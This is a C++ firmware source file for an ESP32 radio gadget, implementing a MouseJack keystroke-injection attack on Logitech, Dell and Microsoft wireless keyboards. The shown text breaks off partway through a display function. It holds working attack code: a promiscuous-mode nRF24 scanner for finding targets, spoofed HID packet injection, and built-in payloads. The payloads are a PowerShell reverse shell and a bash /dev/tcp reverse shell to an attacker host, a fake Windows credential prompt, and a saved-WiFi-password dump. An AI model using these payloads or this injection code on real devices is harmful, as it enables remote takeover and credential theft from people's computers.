// ===========================================================================
// HailCat MouseJack - split out of nrf24_attacks.cpp (Stage 4).
// Body is verbatim, including the namespace wrapper.
#include "nrf24/nrf24_common.h"
#include "nrf24_attacks.h"
#include "nrf24_config.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include <SPI.h>

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// MOUSEJACK - Wireless Keyboard Keystroke Injection
// Injects into Logitech Unifying, Dell, Microsoft 2.4GHz keyboards
// Ref: Bastille Research, Marc Newlin nrf-research-firmware, nRF24-Playset
// ═══════════════════════════════════════════════════════════════════════════

namespace MouseJack {

// ── Payload definitions ───────────────────────────────────────────────────
#define MJ_MAX_PAYLOAD_LEN 256

enum MjPayloadType {
    MJ_REVSHELL_PS = 0,    // PowerShell reverse shell
    MJ_REVSHELL_BASH,      // Bash reverse shell
    MJ_CRED_HARVEST,       // Credential harvester
    MJ_WIFI_EXFIL,         // WiFi password dump
    MJ_CUSTOM_STRING,      // User-entered text
    MJ_PAYLOAD_COUNT       // 5
};

static const char* const MJ_PAYLOAD_NAMES[] = {
    "RevShell PS",
    "RevShell Bash",
    "Cred Harvest",
    "WiFi Exfil",
    "Custom Text"
};

// Pre-built payload strings (PROGMEM for flash storage)
// Reverse Shell (PowerShell): Win+R → powershell one-liner
static const char MJ_PS_REVSHELL[] PROGMEM =
    "powershell -NoP -W Hidden -Exec Bypass -C "
    "\"$c=New-Object Net.Sockets.TCPClient('LHOST',LPORT);"
    "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
    "while(($i=$s.Read($b,0,$b.Length))-ne 0){"
    "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
    "$r=(iex $d 2>&1|Out-String);"
    "$t=[text.encoding]::ASCII.GetBytes($r);"
    "$s.Write($t,0,$t.Length)}\"";

// Reverse Shell (Bash): Ctrl+Alt+T → bash one-liner
static const char MJ_BASH_REVSHELL[] PROGMEM =
    "bash -i >& /dev/tcp/LHOST/LPORT 0>&1";

// Credential Harvester: PowerShell fake login
static const char MJ_CRED_HARVEST_CMD[] PROGMEM =
    "powershell -W Hidden -C "
    "\"Add-Type -A System.Windows.Forms;"
    "$f=New-Object Windows.Forms.Form;"
    "$f.Text='Windows Security';"
    "$f.Size='350,200';"
    "$l=New-Object Windows.Forms.Label;"
    "$l.Text='Enter credentials:';"
    "$l.Location='20,20';"
    "$u=New-Object Windows.Forms.TextBox;"
    "$u.Location='20,50';$u.Width=290;"
    "$p=New-Object Windows.Forms.TextBox;"
    "$p.Location='20,80';$p.Width=290;"
    "$p.PasswordChar='*';"
    "$b=New-Object Windows.Forms.Button;"
    "$b.Text='OK';$b.Location='120,120';"
    "$b.Add_Click({$f.Tag=$u.Text+':'+$p.Text;$f.Close()});"
    "$f.Controls.AddRange(@($l,$u,$p,$b));"
    "$f.ShowDialog()|Out-Null;"
    "$f.Tag|Out-File $env:TEMP\\c.txt\"";

// WiFi Exfil: netsh dump saved WiFi passwords
static const char MJ_WIFI_EXFIL_CMD[] PROGMEM =
    "powershell -W Hidden -C "
    "\"netsh wlan show profiles|"
    "Select-String ':\\s(.+)$'|"
    "ForEach{$n=$_.Matches.Groups[1].Value.Trim();"
    "$p=(netsh wlan show profile $n key=clear|"
    "Select-String 'Key Content\\s+:\\s(.+)$').Matches.Groups[1].Value;"
    "\\\"$n : $p\\\"}|Out-File $env:TEMP\\w.txt\"";

// ── State ─────────────────────────────────────────────────────────────────
struct MjState {
    uint8_t targetAddr[5];
    bool    hasTarget;
    int     selectedPayload;
    bool    injecting;
    bool    scanning;
    int     keystrokesTotal;
    int     keystrokesSent;
    int     packetsOk;
    int     packetsFail;
    char    customString[MJ_MAX_PAYLOAD_LEN];
    int     customLen;
    uint8_t targetChannel;
    uint8_t deviceType;        // 0xC1=keyboard, 0xC2=mouse, 0x0F=HID
    bool    testOk;            // last test keystroke result
    unsigned long testTime;    // millis() of last test (for 1.5s flash)
};

static const char* getDeviceTypeStr(uint8_t dt) {
    switch (dt) {
        case 0xC1: return "KEYBOARD";
        case 0xC2: return "MOUSE";
        case 0x0F: return "HID DEVICE";
        default:   return "UNKNOWN";
    }
}

static MjState* mj = nullptr;
static bool mjExitRequested = false;
static bool mjUiDrawn = false;
static unsigned long mjLastDisplay = 0;

// ── Dual-core injection task ──────────────────────────────────────────────
static TaskHandle_t mjTaskHandle = NULL;
static volatile bool mjTaskRunning = false;
static volatile bool mjTaskDone = false;

static void mjTxTask(void* param) {
    MjState* st = (MjState*)param;

    // Reinit SPI on Core 0
    SPI.end();
    delay(5);
    SPI.begin(RADIO_SPI_SCK, RADIO_SPI_MISO, RADIO_SPI_MOSI, NRF24_CSN);
    delay(5);

    if (!nrf24Radio.begin()) {
        Serial.println("[MOUSEJACK] Core 0: NRF24 begin() FAILED");
        mjTaskDone = true;
        vTaskDelete(NULL);
        return;
    }

    // Configure for Logitech Unifying injection
    // Auto-ack OFF — receiver won't ACK spoofed packets from unpaired transmitter
    // TX success = packet transmitted. Verify injection visually on target screen.
    nrf24Radio.setAutoAck(false);
    nrf24Radio.setDataRate(RF24_2MBPS);
    nrf24Radio.setCRCLength(RF24_CRC_16);
    nrf24Radio.setPALevel(RF24_PA_MAX);
    nrf24Radio.setPayloadSize(10);
    nrf24Radio.openWritingPipe(st->targetAddr);
    nrf24Radio.stopListening();

    if (st->targetChannel > 0 && st->targetChannel <= 125) {
        nrf24Radio.setChannel(st->targetChannel);
    }

    Serial.printf("[MOUSEJACK] Core 0: TX ready, target=%02X:%02X:%02X:%02X:%02X ch=%d\n",
        st->targetAddr[0], st->targetAddr[1], st->targetAddr[2],
        st->targetAddr[3], st->targetAddr[4], st->targetChannel);

    // Get the payload string
    char payloadBuf[MJ_MAX_PAYLOAD_LEN];
    const char* payload = nullptr;

    switch (st->selectedPayload) {
        case MJ_REVSHELL_PS:
            strncpy_P(payloadBuf, MJ_PS_REVSHELL, sizeof(payloadBuf) - 1);
            payloadBuf[sizeof(payloadBuf) - 1] = '\0';
            payload = payloadBuf;
            break;
        case MJ_REVSHELL_BASH:
            strncpy_P(payloadBuf, MJ_BASH_REVSHELL, sizeof(payloadBuf) - 1);
            payloadBuf[sizeof(payloadBuf) - 1] = '\0';
            payload = payloadBuf;
            break;
        case MJ_CRED_HARVEST:
            strncpy_P(payloadBuf, MJ_CRED_HARVEST_CMD, sizeof(payloadBuf) - 1);
            payloadBuf[sizeof(payloadBuf) - 1] = '\0';
            payload = payloadBuf;
            break;
        case MJ_WIFI_EXFIL:
            strncpy_P(payloadBuf, MJ_WIFI_EXFIL_CMD, sizeof(payloadBuf) - 1);
            payloadBuf[sizeof(payloadBuf) - 1] = '\0';
            payload = payloadBuf;
            break;
        case MJ_CUSTOM_STRING:
            payload = st->customString;
            break;
        default:
            payload = "echo HaleHound";
            break;
    }

    st->keystrokesTotal = strlen(payload);
    st->keystrokesSent = 0;
    st->packetsOk = 0;
    st->packetsFail = 0;

    // Pre-sequence: open Run dialog (Win+R) for PowerShell payloads
    if (st->selectedPayload == MJ_REVSHELL_PS ||
        st->selectedPayload == MJ_CRED_HARVEST ||
        st->selectedPayload == MJ_WIFI_EXFIL) {
        // GUI + R
        uint8_t pkt[10] = {0x00, 0xC1, 0x08, 0x00, 0x15, 0, 0, 0, 0, 0};  // GUI=0x08, r=0x15
        uint8_t lrc = 0;
        for (int i = 0; i < 9; i++) lrc ^= pkt[i];
        pkt[9] = lrc;
        nrf24Radio.write(pkt, 10);
        delay(5);
        // Release
        memset(pkt + 2, 0, 7);
        lrc = 0;
        for (int i = 0; i < 9; i++) lrc ^= pkt[i];
        pkt[9] = lrc;
        nrf24Radio.write(pkt, 10);
        delay(500);  // Wait for Run dialog to open
    }
    // Bash reverse shell: Ctrl+Alt+T to open terminal
    else if (st->selectedPayload == MJ_REVSHELL_BASH) {
        // Ctrl+Alt+T = 0x01|0x04 = 0x05, key T = 0x17
        uint8_t pkt[10] = {0x00, 0xC1, 0x05, 0x00, 0x17, 0, 0, 0, 0, 0};
        uint8_t lrc = 0;
        for (int i = 0; i < 9; i++) lrc ^= pkt[i];
        pkt[9] = lrc;
        nrf24Radio.write(pkt, 10);
        delay(5);
        memset(pkt + 2, 0, 7);
        lrc = 0;
        for (int i = 0; i < 9; i++) lrc ^= pkt[i];
        pkt[9] = lrc;
        nrf24Radio.write(pkt, 10);
        delay(800);  // Wait for terminal to open
    }

    // Inject payload string character by character
    while (mjTaskRunning && st->keystrokesSent < st->keystrokesTotal) {
        char c = payload[st->keystrokesSent];
        uint8_t key = 0, mod = 0;

        // Same keymap as nrf24InjectString
        if (c >= 'a' && c <= 'z') { key = 0x04 + (c - 'a'); }
        else if (c >= 'A' && c <= 'Z') { key = 0x04 + (c - 'A'); mod = 0x02; }
        else if (c >= '1' && c <= '9') { key = 0x1E + (c - '1'); }
        else if (c == '0') { key = 0x27; }
        else {
            switch (c) {
                case ' ':  key = 0x2C; break;
                case '\n': key = 0x28; break;
                case '\t': key = 0x2B; break;
                case '-':  key = 0x2D; break;
                case '=':  key = 0x2E; break;
                case '[':  key = 0x2F; break;
                case ']':  key = 0x30; break;
                case '\\': key = 0x31; break;
                case ';':  key = 0x33; break;
                case '\'': key = 0x34; break;
                case '`':  key = 0x35; break;
                case ',':  key = 0x36; break;
                case '.':  key = 0x37; break;
                case '/':  key = 0x38; break;
                case '!':  key = 0x1E; mod = 0x02; break;
                case '@':  key = 0x1F; mod = 0x02; break;
                case '#':  key = 0x20; mod = 0x02; break;
                case '$':  key = 0x21; mod = 0x02; break;
                case '%':  key = 0x22; mod = 0x02; break;
                case '^':  key = 0x23; mod = 0x02; break;
                case '&':  key = 0x24; mod = 0x02; break;
                case '*':  key = 0x25; mod = 0x02; break;
                case '(':  key = 0x26; mod = 0x02; break;
                case ')':  key = 0x27; mod = 0x02; break;
                case '_':  key = 0x2D; mod = 0x02; break;
                case '+':  key = 0x2E; mod = 0x02; break;
                case '{':  key = 0x2F; mod = 0x02; break;
                case '}':  key = 0x30; mod = 0x02; break;
                case '|':  key = 0x31; mod = 0x02; break;
                case ':':  key = 0x33; mod = 0x02; break;
                case '"':  key = 0x34; mod = 0x02; break;
                case '~':  key = 0x35; mod = 0x02; break;
                case '<':  key = 0x36; mod = 0x02; break;
                case '>':  key = 0x37; mod = 0x02; break;
                case '?':  key = 0x38; mod = 0x02; break;
                default:   st->keystrokesSent++; continue;
            }
        }

        if (key) {
            // Build Logitech packet with LRC
            uint8_t pkt[10] = {0x00, 0xC1, mod, 0x00, key, 0, 0, 0, 0, 0};
            uint8_t lrc = 0;
            for (int i = 0; i < 9; i++) lrc ^= pkt[i];
            pkt[9] = lrc;

            bool ok = nrf24Radio.write(pkt, 10);
            if (ok) st->packetsOk++; else st->packetsFail++;

            // Key release
            delay(5);
            pkt[2] = 0; pkt[4] = 0;
            lrc = 0;
            for (int i = 0; i < 9; i++) lrc ^= pkt[i];
            pkt[9] = lrc;
            nrf24Radio.write(pkt, 10);

            delay(10);  // 10ms between keystrokes
        }

        st->keystrokesSent++;
    }

    // Send Enter to execute
    if (mjTaskRunning) {
        uint8_t pkt[10] = {0x00, 0xC1, 0x00, 0x00, 0x28, 0, 0, 0, 0, 0};  // Enter
        uint8_t lrc = 0;
        for (int i = 0; i < 9; i++) lrc ^= pkt[i];
        pkt[9] = lrc;
        nrf24Radio.write(pkt, 10);
        delay(5);
        pkt[4] = 0;
        lrc = 0;
        for (int i = 0; i < 9; i++) lrc ^= pkt[i];
        pkt[9] = lrc;
        nrf24Radio.write(pkt, 10);
    }

    st->injecting = false;

    // Cleanup
    nrf24Radio.flush_tx();
    nrf24Radio.powerDown();
    SPI.end();

    Serial.printf("[MOUSEJACK] Core 0: Injection complete, %d/%d sent, %d ok, %d fail\n",
        st->keystrokesSent, st->keystrokesTotal, st->packetsOk, st->packetsFail);

    mjTaskHandle = NULL;
    mjTaskDone = true;
    vTaskDelete(NULL);
}

static void startMjTask() {
    if (mjTaskHandle != NULL || mj == nullptr) return;
    mj->injecting = true;
    mjTaskRunning = true;
    mjTaskDone = false;
    xTaskCreatePinnedToCore(mjTxTask, "MJack", 8192, mj, 1, &mjTaskHandle, 0);
}

static void stopMjTask() {
    if (mjTaskHandle == NULL) return;
    mjTaskRunning = false;
    unsigned long start = millis();
    while (!mjTaskDone && millis() - start < 500) delay(10);
    mjTaskHandle = NULL;
}

// ── Dual-core scan task (promiscuous mode device discovery) ───────────────
static TaskHandle_t mjScanHandle = NULL;
static volatile bool mjScanRunning = false;
static volatile bool mjScanDone = false;
static volatile int  mjScanProgress = 0;    // 0-100
static volatile int  mjScanPass = 1;        // 1-3
static volatile int  mjScanCh = 0;          // current channel being scanned
static volatile bool mjScanFound = false;
static uint8_t mjFoundAddr[5] = {0};
static volatile uint8_t mjFoundChannel = 0;
static volatile uint8_t mjFoundType = 0;

// Logitech Unifying channels (24 frequencies)
static const uint8_t mjLogitechCh[] = {
    2, 5, 8, 17, 23, 26, 29, 32, 35, 38, 41, 44,
    47, 50, 53, 56, 59, 62, 65, 68, 71, 74, 77, 80
};
#define MJ_LOGI_CH_COUNT 24

static void mjScanTask(void* param) {
    // Reinit SPI on Core 0
    SPI.end();
    delay(5);
    SPI.begin(18, 19, 23);
    SPI.setFrequency(8000000);

    // Configure pins
    pinMode(NRF_CE, OUTPUT);
    pinMode(NRF_CSN, OUTPUT);
    digitalWrite(NRF_CE, LOW);
    digitalWrite(NRF_CSN, HIGH);

    // Deselect other SPI devices
    #ifndef NMRF_HAT
    pinMode(CC1101_CS, OUTPUT);
    digitalWrite(CC1101_CS, HIGH);
    #endif
    pinMode(SD_CS, OUTPUT);
    digitalWrite(SD_CS, HIGH);

    delay(10);

    // Power up
    snWriteReg(_NRF24_CONFIG, 0x02);  // PWR_UP
    delayMicroseconds(1500);

    // Promiscuous config (identical to Sniffer)
    snWriteReg(_NRF24_SETUP_AW, 0x00);    // 2-byte illegal address width
    snWriteReg(_NRF24_EN_AA, 0x00);        // No auto-ack
    snWriteReg(_NRF24_EN_RXADDR, 0x03);    // Pipes 0+1
    snWriteReg(_NRF24_RF_SETUP, 0x09);     // 2Mbps, -6dBm
    snWriteReg(0x11, 32);                   // RX_PW_P0 = 32
    snWriteReg(0x12, 32);                   // RX_PW_P1 = 32

    const uint8_t a0[] = {0xAA, 0x55};
    const uint8_t a1[] = {0x55, 0xAA};
    snWriteRegMulti(_NRF24_RX_ADDR_P0, a0, 2);
    snWriteRegMulti(_NRF24_RX_ADDR_P1, a1, 2);

    snFlushRx();
    snWriteReg(0x07, 0x70);  // Clear IRQ flags

    // RX mode, CRC disabled, power up
    snWriteReg(_NRF24_CONFIG, 0x03);
    delayMicroseconds(1500);
    digitalWrite(NRF_CE, HIGH);
    delayMicroseconds(130);

    #if CYD_DEBUG
    Serial.println("[MOUSEJACK] Core 0: Scan started");
    #endif

    uint8_t rxBuf[32];
    int totalSteps = MJ_LOGI_CH_COUNT * 3;  // 24 channels × 3 passes
    int step = 0;

    for (int pass = 1; pass <= 3 && mjScanRunning && !mjScanFound; pass++) {
        mjScanPass = pass;
        for (int ci = 0; ci < MJ_LOGI_CH_COUNT && mjScanRunning && !mjScanFound; ci++) {
            uint8_t ch = mjLogitechCh[ci];
            mjScanCh = ch;
            step++;
            mjScanProgress = (step * 100) / totalSteps;

            // Set channel
            snWriteReg(_NRF24_RF_CH, ch);
            snFlushRx();

            // Dwell 100ms — read FIFO repeatedly
            unsigned long dwellEnd = millis() + 100;
            while (millis() < dwellEnd && mjScanRunning && !mjScanFound) {
                int n = snReadPayload(rxBuf, 32);
                if (n == 0) {
                    delayMicroseconds(200);
                    continue;
                }

                if (isNoise(rxBuf, n)) continue;

                // Check for HID frame types (byte 5 = frame type after 5-byte address)
                uint8_t frameType = (n > 5) ? rxBuf[5] : 0x00;
                if (frameType == 0xC1 || frameType == 0xC2 || frameType == 0x0F) {
                    // Found a HID device!
                    memcpy(mjFoundAddr, rxBuf, 5);
                    mjFoundChannel = ch;
                    mjFoundType = frameType;
                    mjScanFound = true;
                    mjScanProgress = 100;

                    #if CYD_DEBUG
                    Serial.printf("[MOUSEJACK] FOUND device: %02X:%02X:%02X:%02X:%02X ch=%d type=0x%02X\n",
                        mjFoundAddr[0], mjFoundAddr[1], mjFoundAddr[2],
                        mjFoundAddr[3], mjFoundAddr[4], ch, frameType);
                    #endif
                    break;
                }
            }

            vTaskDelay(1);  // Yield between channels
        }
    }

    // Cleanup — restore SETUP_AW before exit
    digitalWrite(NRF_CE, LOW);
    snWriteReg(_NRF24_SETUP_AW, 0x03);  // Restore 5-byte address width
    snWriteReg(_NRF24_CONFIG, 0x00);     // Power down
    nrf24ExitPromiscuous();

    #if CYD_DEBUG
    Serial.printf("[MOUSEJACK] Core 0: Scan done, found=%d\n", (int)mjScanFound);
    #endif

    mjScanHandle = NULL;
    mjScanDone = true;
    vTaskDelete(NULL);
}

static void startMjScan() {
    if (mjScanHandle != NULL) return;
    mjScanRunning = true;
    mjScanDone = false;
    mjScanFound = false;
    mjScanProgress = 0;
    mjScanPass = 1;
    mjScanCh = 0;
    mjFoundType = 0;
    memset(mjFoundAddr, 0, 5);
    mjFoundChannel = 0;
    if (mj) mj->scanning = true;
    xTaskCreatePinnedToCore(mjScanTask, "MJScan", 6144, NULL, 1, &mjScanHandle, 0);
}

static void stopMjScan() {
    if (mjScanHandle == NULL) return;
    mjScanRunning = false;
    unsigned long start = millis();
    while (!mjScanDone && millis() - start < 500) delay(10);
    mjScanHandle = NULL;
    if (mj) mj->scanning = false;
}

// ── Icon bar ──────────────────────────────────────────────────────────────
#define MJ_ICON_NUM 5
static const int mjIconX[MJ_ICON_NUM] = {10, SCALE_X(50), SCALE_X(90), SCALE_X(130), SCALE_X(170)};
static const unsigned char* const mjIcons[MJ_ICON_NUM] = {
    bitmap_icon_go_back,   // [0] Back
    bitmap_icon_scanner,   // [1] Scan
    bitmap_icon_key,       // [2] Test keystroke
    bitmap_icon_start,     // [3] Inject / Stop
    bitmap_icon_RIGHT      // [4] Next payload
};

static void drawMjIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_GUNMETAL);
    for (int i = 0; i < MJ_ICON_NUM; i++) {
        tft.drawBitmap(mjIconX[i], ICON_BAR_Y, mjIcons[i], 16, 16, HALEHOUND_MAGENTA);
    }
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

// ── Test key feature (send harmless right-arrow to verify injection) ─────
static void mjTestKey() {
    if (!mj || !mj->hasTarget || mj->scanning || mj->injecting) return;

    nrf24ClaimSPI();
    delay(10);

    if (!nrf24Radio.begin()) {
        nrf24ReleaseSPI();
        mj->testOk = false;
        mj->testTime = millis();
        return;
    }

    nrf24Radio.setAutoAck(false);
    nrf24Radio.setDataRate(RF24_2MBPS);
    nrf24Radio.setCRCLength(RF24_CRC_16);
    nrf24Radio.setPALevel(RF24_PA_MAX);
    nrf24Radio.setPayloadSize(10);
    nrf24Radio.setChannel(mj->targetChannel);
    nrf24Radio.openWritingPipe(mj->targetAddr);
    nrf24Radio.stopListening();

    // Right-arrow key (HID 0x4F, no modifier) — harmless cursor move
    uint8_t pkt[10] = {0x00, 0xC1, 0x00, 0x00, 0x4F, 0, 0, 0, 0, 0};
    uint8_t lrc = 0;
    for (int i = 0; i < 9; i++) lrc ^= pkt[i];
    pkt[9] = lrc;

    bool ok = nrf24Radio.write(pkt, 10);

    // Key release
    delay(5);
    pkt[4] = 0;
    lrc = 0;
    for (int i = 0; i < 9; i++) lrc ^= pkt[i];
    pkt[9] = lrc;
    nrf24Radio.write(pkt, 10);

    nrf24Radio.powerDown();
    nrf24ReleaseSPI();

    mj->testOk = ok;
    mj->testTime = millis();
}

// ── Skull row ─────────────────────────────────────────────────────────────
#define MJ_SKULL_Y    SCALE_Y(282)
#define MJ_SKULL_NUM  8
static const unsigned char* const mjSkulls[MJ_SKULL_NUM] = {
    bitmap_icon_skull_wifi, bitmap_icon_skull_bluetooth, bitmap_icon_skull_jammer,
    bitmap_icon_skull_subghz, bitmap_icon_skull_ir, bitmap_icon_skull_tools,
    bitmap_icon_skull_setting, bitmap_icon_skull_about
};
static int mjSkullFrame = 0;

static void drawMjSkulls() {
    int skullStartX = 10;
    int skullSpacing = SCALE_X(28);

    for (int i = 0; i < MJ_SKULL_NUM; i++) {
        int x = skullStartX + (i * skullSpacing);
        tft.fillRect(x, MJ_SKULL_Y, 16, 16, TFT_BLACK);

        uint16_t color;
        if (mj && (mj->injecting || mj->scanning)) {
            int phase = (mjSkullFrame + i) % 8;
            if (phase < 4) {
                float ratio = phase / 3.0f;
                uint8_t r = (uint8_t)(ratio * 255);
                uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
                uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
                color = tft.color565(r, g, b);
            } else {
                float ratio = (phase - 4) / 3.0f;
                uint8_t r = 255 - (uint8_t)(ratio * 255);
                uint8_t g = 28 + (uint8_t)(ratio * (207 - 28));
                uint8_t b = 82 + (uint8_t)(ratio * (255 - 82));
                color = tft.color565(r, g, b);
            }
        } else {
            color = HALEHOUND_GUNMETAL;
        }
        tft.drawBitmap(x, MJ_SKULL_Y, mjSkulls[i], 16, 16, color);
    }

    int labelX = skullStartX + (MJ_SKULL_NUM * skullSpacing) + 5;
    tft.fillRect(labelX, MJ_SKULL_Y, 50, 16, TFT_BLACK);
    uint16_t skullLblCol = HALEHOUND_GUNMETAL;
    const char* skullLbl = "RDY";
    if (mj && mj->injecting) { skullLblCol = HALEHOUND_HOTPINK; skullLbl = "TX!"; }
    else if (mj && mj->scanning) { skullLblCol = HALEHOUND_CYAN; skullLbl = "RX"; }
    else if (mj && mj->testTime > 0 && (millis() - mj->testTime < 1500)) {
        skullLblCol = mj->testOk ? HALEHOUND_BRIGHT : HALEHOUND_HOTPINK;
        skullLbl = mj->testOk ? "OK" : "FAIL";
    }
    tft.setTextColor(skullLblCol, TFT_BLACK);
    tft.setTextSize(1);
    tft.setCursor(labelX, MJ_SKULL_Y + 4);
    tft.print(skullLbl);

    mjSkullFrame++;
}

// ── Header (title + status) ──────────────────────────────────────────────
static void drawMjHeader() {
    tft.fillRect(0, CONTENT_Y_START, SCREEN_WIDTH, SCALE_Y(50), TFT_BLACK);

    drawGlitchText(SCALE_Y(55), "MOUSEJACK", &Nosifer_Regular10pt7b);

    if (mj && mj->scanning) {
        drawGlitchStatus(SCALE_Y(72), "SCANNING", HALEHOUND_CYAN);
    } else if (mj && mj->injecting) {
        drawGlitchStatus(SCALE_Y(72), "INJECTING", HALEHOUND_HOTPINK);
    } else if (mj && mj->keystrokesSent > 0) {
        drawGlitchStatus(SCALE_Y(72), "COMPLETE", HALEHOUND_BRIGHT);
    } else {
        drawGlitchStatus(SCALE_Y(72), "STANDBY", HALEHOUND_GUNMETAL);
    }

    tft.drawLine(0, SCALE_Y(82), SCREEN_WIDTH, SCALE_Y(82), HALEHOUND_HOTPINK);
}

// ── Draw target frame only ───────────────────────────────────────────────
static void drawMjTargetFrame() {
    int frameY = SCALE_Y(86);
    int frameH = SCALE_H(55);

    // Clear inside frame only (avoid redrawing borders when not needed)
    tft.fillRect(12, frameY + 2, CONTENT_INNER_W - 4, frameH - 4, TFT_BLACK);

    // Borders
    tft.drawRoundRect(10, frameY, CONTENT_INNER_W, frameH, 6, HALEHOUND_VIOLET);
    tft.drawRoundRect(11, frameY + 1, CONTENT_INNER_W - 2, frameH - 2, 5, HALEHOUND_GUNMETAL);

    if (mj->hasTarget) {
        // Device type with flanking skulls — size 2, centered
        const char* devStr = getDeviceTypeStr(mj->deviceType);
        int devLen = strlen(devStr);
        int devPixW = devLen * 12;  // size 2 = 12px per char
        int devX = (SCREEN_WIDTH - devPixW) / 2;
        tft.drawBitmap(devX - 20, frameY + 6, bitmap_icon_skull_wifi, 16, 16, HALEHOUND_BRIGHT);
        tft.setTextSize(2);
        tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
        tft.setCursor(devX, frameY + 6);
        tft.print(devStr);
        tft.drawBitmap(devX + devPixW + 4, frameY + 6, bitmap_icon_skull_wifi, 16, 16, HALEHOUND_BRIGHT);

        // Address + Channel
        tft.setTextSize(1);
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(18, frameY + 26);
        tft.printf("%02X:%02X:%02X:%02X:%02X",
            mj->targetAddr[0], mj->targetAddr[1], mj->targetAddr[2],
            mj->targetAddr[3], mj->targetAddr[4]);
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.setCursor(SCALE_X(130), frameY + 26);
        tft.printf("CH:%d", mj->targetChannel);

        // Test result — third line (flashes for 1.5s after test)
        if (mj->testTime > 0) {
            tft.setCursor(18, frameY + 40);
            if (millis() - mj->testTime < 1500) {
                if (mj->testOk) {
                    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
                    tft.print("TEST: OK  ");
                } else {
                    tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
                    tft.print("TEST: FAIL");
                }
            } else {
                tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
                tft.printf("TEST: %s%s", mj->testOk ? "OK" : "FAIL", mj->testOk ? "  " : "");
            }
        }
    } else {
        tft.setTextSize(2);
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        int noTgtX = (SCREEN_WIDTH - (9 * 12)) / 2;
        tft.setCursor(noTgtX, frameY + 10);
        tft.print("NO TARGET");
        tft.setTextSize(1);
        int hintX = (SCREEN_WIDTH - (15 * 6)) / 2;
        tft.setCursor(hintX, frameY + 32);
        tft.print("(tap Scan icon)");
    }
}

// ── Draw action button only ──────────────────────────────────────────────
static void drawMjActionBtn() {
    int btnY = SCALE_Y(148);
    int btnH = SCALE_H(34);
    int btnX = 10;
    int btnW = CONTENT_INNER_W;

    uint16_t btnBorder, btnTextCol;
    const char* btnText;
    bool showSkulls = false;

    if (mj->injecting) {
        btnBorder = HALEHOUND_HOTPINK;
        btnTextCol = HALEHOUND_HOTPINK;
        btnText = "STOP INJECT";
        showSkulls = true;
    } else if (mj->scanning) {
        btnBorder = HALEHOUND_GUNMETAL;
        btnTextCol = HALEHOUND_GUNMETAL;
        btnText = "SCANNING...";
    } else if (!mj->hasTarget) {
        btnBorder = HALEHOUND_GUNMETAL;
        btnTextCol = HALEHOUND_GUNMETAL;
        btnText = "NO TARGET";
    } else {
        btnBorder = HALEHOUND_MAGENTA;
        btnTextCol = HALEHOUND_MAGENTA;
        btnText = "START INJECT";
        showSkulls = true;
    }

    tft.fillRoundRect(btnX, btnY, btnW, btnH, 5, HALEHOUND_DARK);
    tft.drawRoundRect(btnX, btnY, btnW, btnH, 5, btnBorder);
    tft.drawRoundRect(btnX + 1, btnY + 1, btnW - 2, btnH - 2, 4, btnBorder);

    if (showSkulls) {
        tft.drawBitmap(btnX + 6, btnY + 9, bitmap_icon_skull_wifi, 16, 16, btnBorder);
        tft.drawBitmap(btnX + btnW - 22, btnY + 9, bitmap_icon_skull_wifi, 16, 16, btnBorder);
    }

    tft.setTextSize(2);
    tft.setTextColor(btnTextCol);
    int txtLen = strlen(btnText);
    int txtPixW = txtLen * 12;
    int txtX = btnX + (btnW - txtPixW) / 2;
    tft.setCursor(txtX, btnY + 9);
    tft.print(btnText);
    tft.setTextSize(1);
}

// ── Draw payload selector line only ──────────────────────────────────────
static void drawMjPayloadLine() {
    int y = SCALE_Y(188);
    // Clear the line (payload names vary in length)
    tft.fillRect(10, y, SCREEN_WIDTH - 20, 10, TFT_BLACK);
    tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
    tft.setCursor(10, y);
    tft.print("PAYLOAD: ");
    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
    tft.print("\x10 ");
    tft.print(MJ_PAYLOAD_NAMES[mj->selectedPayload]);
}

// ── Draw status area only (progress bars + stats) ────────────────────────
static void drawMjStatus() {
    int y = SCALE_Y(204);
    // Clear status area only (between payload line and skulls)
    tft.fillRect(0, y, SCREEN_WIDTH, MJ_SKULL_Y - y - 4, TFT_BLACK);

    if (mj->scanning) {
        int barX = 10;
        int barW = SCREEN_WIDTH - 20;
        int barH = SCALE_H(16);
        tft.drawRoundRect(barX, y, barW, barH, 3, HALEHOUND_CYAN);
        int progress = (mjScanProgress * (barW - 4)) / 100;
        if (progress > 0) {
            tft.fillRoundRect(barX + 2, y + 2, progress, barH - 4, 2, HALEHOUND_CYAN);
        }
        y += barH + 4;
        tft.setTextColor(HALEHOUND_CYAN, TFT_BLACK);
        tft.setCursor(10, y);
        tft.printf("PASS %d/3  CH:%d  [%d%%]", (int)mjScanPass, (int)mjScanCh, (int)mjScanProgress);
    } else if (mj->injecting) {
        int barX = 10;
        int barW = SCREEN_WIDTH - 20;
        int barH = SCALE_H(16);
        tft.drawRoundRect(barX, y, barW, barH, 3, HALEHOUND_MAGENTA);
        int progress = 0;
        if (mj->keystrokesTotal > 0) {
            progress = (mj->keystrokesSent * (barW - 4)) / mj->keystrokesTotal;
        }
        if (progress > 0) {
            tft.fillRoundRect(barX + 2, y + 2, progress, barH - 4, 2, HALEHOUND_HOTPINK);
        }
        y += barH + 4;
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(10, y);
        tft.printf("TX:%d/%d  OK:%d  FAIL:%d",
